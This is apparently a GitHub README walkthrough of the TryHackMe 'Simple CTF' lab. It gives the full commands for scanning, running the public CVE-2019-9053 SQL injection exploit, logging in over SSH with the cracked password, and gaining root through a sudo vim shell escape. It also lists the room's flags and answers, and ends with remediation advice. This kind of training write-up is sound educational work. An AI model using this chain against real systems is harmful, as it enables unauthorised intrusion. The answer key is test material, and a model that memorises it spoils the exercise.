# 🧩 Simple CTF — TryHackMe Walkthrough

> Directory enumeration → unauthenticated SQLi (CVE-2019-9053) → SSH foothold → GTFOBins privilege escalation → root.

![Platform](https://img.shields.io/badge/platform-TryHackMe-red)
![Difficulty](https://img.shields.io/badge/difficulty-Easy-brightgreen)
![Category](https://img.shields.io/badge/category-Web%20%7C%20SQLi%20%7C%20PrivEsc-blue)
![Tools](https://img.shields.io/badge/tools-Nmap%20%7C%20Gobuster%20%7C%20Exploit--DB%20%7C%20GTFOBins-orange)

---

## 📑 Table of Contents

- [Overview](#-overview)
- [Lab Information](https://github.com/RootedByVivek/simple-ctf-thm-writeup#%EF%B8%8F-lab-information)
- [Tools Used](https://github.com/RootedByVivek/simple-ctf-thm-writeup#%EF%B8%8F-tools-used)
- [Methodology](#-methodology)
  - [1. Reconnaissance — Nmap](#1-reconnaissance--nmap)
  - [2. Web Enumeration](#2-web-enumeration)
  - [3. Finding and Running the Exploit](#3-finding-and-running-the-exploit)
  - [4. SSH Foothold](#4-ssh-foothold)
  - [5. User Flag](#5-user-flag)
  - [6. Enumerating Other Users](#6-enumerating-other-users)
  - [7. Privilege Escalation — GTFOBins](#7-privilege-escalation--gtfobins)
  - [8. Root](#8-root)
- [Room Questions & Answers](#-room-questions--answers)
- [Attack Chain](#-attack-chain)
- [Findings Summary](#-findings-summary)
- [Remediation](https://github.com/RootedByVivek/simple-ctf-thm-writeup#%EF%B8%8F-remediation)
- [Disclaimer](https://github.com/RootedByVivek/simple-ctf-thm-writeup#%EF%B8%8F-disclaimer)

---

## 🧭 Overview

**Simple CTF** is a beginner-friendly TryHackMe room covering the full pentest loop in one easy machine: scanning and enumeration, vulnerability research, exploitation of a known CVE, and privilege escalation via a misconfigured `sudo` rule.

| | |
|---|---|
| **Room** | [Simple CTF — TryHackMe](https://tryhackme.com/room/easyctf) |
| **Target** | `10.49.130.194` (internal lab range) |
| **Attacker host** | Kali Linux |
| **Objective** | Gain initial access, capture `user.txt`, escalate to root, capture `root.txt` |

---

## 🖥️ Lab Information

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd 3.0.3 (anonymous login allowed) |
| 80 | HTTP | Apache httpd 2.4.18 (Ubuntu) |
| 2222 | SSH | OpenSSH 7.2p2 (Ubuntu) |

---

## 🛠️ Tools Used

- `nmap` — service/version discovery
- `gobuster` — directory brute-forcing
- Exploit-DB — public exploit research (CVE-2019-9053)
- `ssh` — remote shell access
- GTFOBins — privilege escalation reference

---

## 🔬 Methodology

### 1. Reconnaissance — Nmap

```bash
nmap -A 10.49.130.194 -p- --min-rate 1000
```

![Nmap full port scan](screenshots/01-nmap-scan.png)

**Result:** Three open ports — FTP (21, anonymous login allowed), HTTP (80), and SSH on a non-standard port (2222).

---

### 2. Web Enumeration

Browsing to the target directly:

![Apache2 default page](screenshots/02-apache-default-page.png)

Just the default Apache landing page. Directory brute-forcing was the next step:

```bash
gobuster dir -u http://10.49.130.194/ -w /usr/share/wordlists/dirb/common.txt
```

![Gobuster directory scan](screenshots/03-gobuster-scan.png)

**Result:** A `/simple` directory (`301`), plus the expected `403`s and a `robots.txt`. Navigating to `/simple/` revealed a default install of **CMS Made Simple**, with the exact version (**2.2.8**) visible in the page footer.

![CMS Made Simple default site](screenshots/04-cms-made-simple-site.png)

---

### 3. Finding and Running the Exploit

A search for the CMS name and version led straight to a known **unauthenticated SQL injection** vulnerability on Exploit-DB.

![Exploit-DB CVE-2019-9053 listing](screenshots/05-exploit-db-cve-page.png)

**Finding:** CVE-2019-9053 — unauthenticated SQLi affecting CMS Made Simple ≤ 2.2.9.

The public exploit (`46635.py`) supports an optional password-cracking flag:

```bash
python2 46635.py -u http://10.49.130.194/simple/ --crack -w /usr/share/wordlists/rockyou.txt
```

![Running the exploit](screenshots/06-exploit-command.png)

**Result:**

```
[+] Salt for password found: 1dac0d92e9fa6bb2
[+] Username found: mitch
[+] Email found: admin@adminZ
[+] Password found: 0c01f4468bd75d7a84c7eb73846e8d96
[+] Password cracked: secret
```

![Exploit output — cracked credentials](screenshots/07-exploit-output-cracked-password.png)

A valid username and plaintext password recovered from an unauthenticated database dump.

---

### 4. SSH Foothold

```bash
ssh mitch@10.49.130.194 -p 2222
# password: secret
```

![SSH login as mitch](screenshots/08-ssh-login-success.png)

✅ Shell access confirmed as `mitch` (`uid=1001`).

---

### 5. User Flag

```bash
ls
cat user.txt
```

![user.txt flag](screenshots/09-user-flag.png)

```
G00d j0b, keep up!
```

---

### 6. Enumerating Other Users

```bash
cd ..
ls
```

![Other users in /home](screenshots/10-other-users-home-dir.png)

```
mitch   sunbath
```

A second user, `sunbath`, exists on the box — noted for completeness, though the privesc path below didn't require pivoting through them.

---

### 7. Privilege Escalation — GTFOBins

```bash
sudo -l
```

![sudo -l output](screenshots/11-sudo-l-output.png)

```
User mitch may run the following commands on Machine:
    (root) NOPASSWD: /usr/bin/vim
```

`mitch` can run `vim` as root with no password. A quick check on **GTFOBins** confirms the exact shell-escape payload:

![GTFOBins vi/vim entry](screenshots/12-gtfobins-vi-page.png)

```
vi -c ':!/bin/sh' /dev/null
```

---

### 8. Root

```bash
sudo vim -c ':!/bin/bash' /dev/null
id
```

![Root shell confirmed via id](screenshots/13-root-shell-id.png)

```
uid=0(root) gid=0(root) groups=0(root)
```

Full root shell obtained. Capturing the final flag:

```bash
cd /root
ls
cat root.txt
```

![root.txt flag](screenshots/14-root-flag.png)

```
W3ll d0n3. You made it!
```

---

## ❓ Room Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | How many services are running under port 1000? | `2` |
| 2 | What is running on the higher port? | `SSH` |
| 3 | What's the CVE you're using against the application? | `CVE-2019-9053` |
| 4 | To what kind of vulnerability is the application vulnerable? | `SQLi` |
| 5 | What's the password? | `secret` |
| 6 | Where can you login with the details obtained? | `SSH` |
| 7 | What's the user flag? | `G00d j0b, keep up!` |
| 8 | Is there another user in the home directory? What's its name? | `sunbath` |
| 9 | What can you leverage to spawn a privileged shell? | `vim` |
| 10 | What's the root flag? | `W3ll d0n3. You made it!` |

---

## 🔗 Attack Chain

```mermaid
flowchart TD
    A[Nmap scan] -->|FTP 21, HTTP 80, SSH 2222| B[Gobuster directory brute-force]
    B -->|/simple found| C[CMS Made Simple 2.2.8 identified]
    C -->|CVE-2019-9053 unauthenticated SQLi| D[Username + cracked password: mitch / secret]
    D -->|SSH on port 2222| E[Shell as mitch]
    E --> F[user.txt captured]
    E -->|sudo -l reveals NOPASSWD vim| G[GTFOBins shell escape]
    G --> H[Root shell]
    H --> I[root.txt captured]
```

---

## 📋 Findings Summary

| # | Finding | Severity | Root Cause |
|---|---------|----------|------------|
| 1 | Anonymous FTP login enabled | Low | Misconfigured vsftpd service |
| 2 | Outdated CMS Made Simple (2.2.8) vulnerable to unauthenticated SQLi | Critical | Unpatched third-party software, CVE-2019-9053 |
| 3 | Weak, dictionary-guessable user password | High | No password complexity policy |
| 4 | `vim` executable permitted via passwordless `sudo` | Critical | Overly permissive `sudoers` configuration |

---

## 🛡️ Remediation

- **Patch or replace CMS Made Simple** — upgrade past 2.2.9, or better, migrate off end-of-life CMS software entirely.
- **Disable anonymous FTP** unless there's a specific, documented business need.
- **Enforce strong password policies** application-wide, including for CMS admin/user accounts that can be dumped via SQLi.
- **Audit `sudoers` entries regularly.** Any binary listed in GTFOBins (vim, find, less, awk, and dozens more) should never be grantable via passwordless `sudo` to a low-privilege account.

---

## ⚠️ Disclaimer

This walkthrough documents activity performed against a **deliberately vulnerable TryHackMe lab machine** for educational purposes only. None of the techniques described here should be used against systems you do not own or do not have explicit written authorization to test.

---

## 👤 Author

**Vivek Kumar Singh**

---

*If this walkthrough helped you, consider ⭐ starring the repo.*
